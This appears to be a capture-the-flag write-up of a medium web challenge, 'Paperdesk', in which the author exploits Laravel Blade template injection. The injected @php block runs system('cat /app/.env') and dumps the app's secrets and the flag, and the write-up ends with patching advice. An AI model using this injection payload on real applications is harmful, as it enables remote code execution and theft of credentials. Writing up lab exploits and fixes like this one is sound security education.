# Paperdesk Writeup | ReCTF 2026

Category: Web
Difficulty: Medium

Paperdesk is an e-ink display console. you write some markup, the app "compiles" it with its templating engine (laravel blade, same as upstream) and shows you the rendered view. the challenge tells you the platform secret is where production keeps it, in the app's environment file, and to go read it. so the goal is clear, get code execution and cat the `.env`.

## First look

the console says every `/api` call needs a bearer token, and you register once to get one.

![paperdesk console](screenshots/01-console.png)

quick aside since i had to look it up, an api token here is just a secret string the app hands you on register that you then send on every api call to prove who you are, same idea as a session cookie but for machine-to-machine calls. register gives you one, you paste it in, done.

## Getting a token and a device

first attempt at registering, i fumbled the curl (had the body format wrong), but the fix is a normal json post,

```
$ curl -i -s -X POST http://localhost:8084/api/register -H 'Content-Type: application/json' -d '{"email":"user@gmail.com","password":"123456"}'
HTTP/1.1 201 Created
{"api_token":"3ced0720e374cd66eb0e74a33478b29c"}
```

pasted the token into the console, clicked Create device (office-desk), and got Device #1 ready.

## Blade injection

the markup box ships with a default that tells you everything you need to know,

```php
@php
    echo "hello from the display";
@endphp
```

so whatever i type gets handed to `BladeCompiler` and evaluated. and `@php ... @endphp` runs raw php. there's no sandbox, the "render sandbox" the challenge keeps mentioning is just blade compiling and running my input. so if i can echo a string, i can run `system()`.

the app lives in `/app` (the webroot is `/var/www/html`, so `../../../app/.env` would work too from there, but the absolute path is simpler). payload,

```php
@php
    system('cat /app/.env');
@endphp
```

hit Render & push, and the rendered output was the whole env file,

![rendered env with flag](screenshots/02-rendered-env.png)

```
APP_NAME=paperdesk
APP_ENV=production
APP_KEY=base64:Zm9ybXMtaXMtbm90LWEtc2VjcmV0LXN0b3JlLXJlYWxseQ==
DB_DSN=sqlite:/var/lib/paperdesk/paperdesk.sqlite
# the platform secret the render sandbox is supposed to keep out of reach
PLATFORM_SECRET=rectf26{bl4d3_c0mp1l3s_wh4t_y0u_g1v3_1t}
```

voila, blade compiled exactly what i gave it, flag included.

```
rectf26{bl4d3_c0mp1l3s_wh4t_y0u_g1v3_1t}
```

## Patching

don't compile user input as blade, ever. `BladeCompiler` turns templates into real php and runs it, so letting a user supply the template is just remote code execution with extra steps. if users need to provide display content, treat it as data and render it through an escaped, non-executing path (plain text, or a tiny whitelisted markup language you control), never through the template engine. there is no safe way to "sandbox" `@php`.
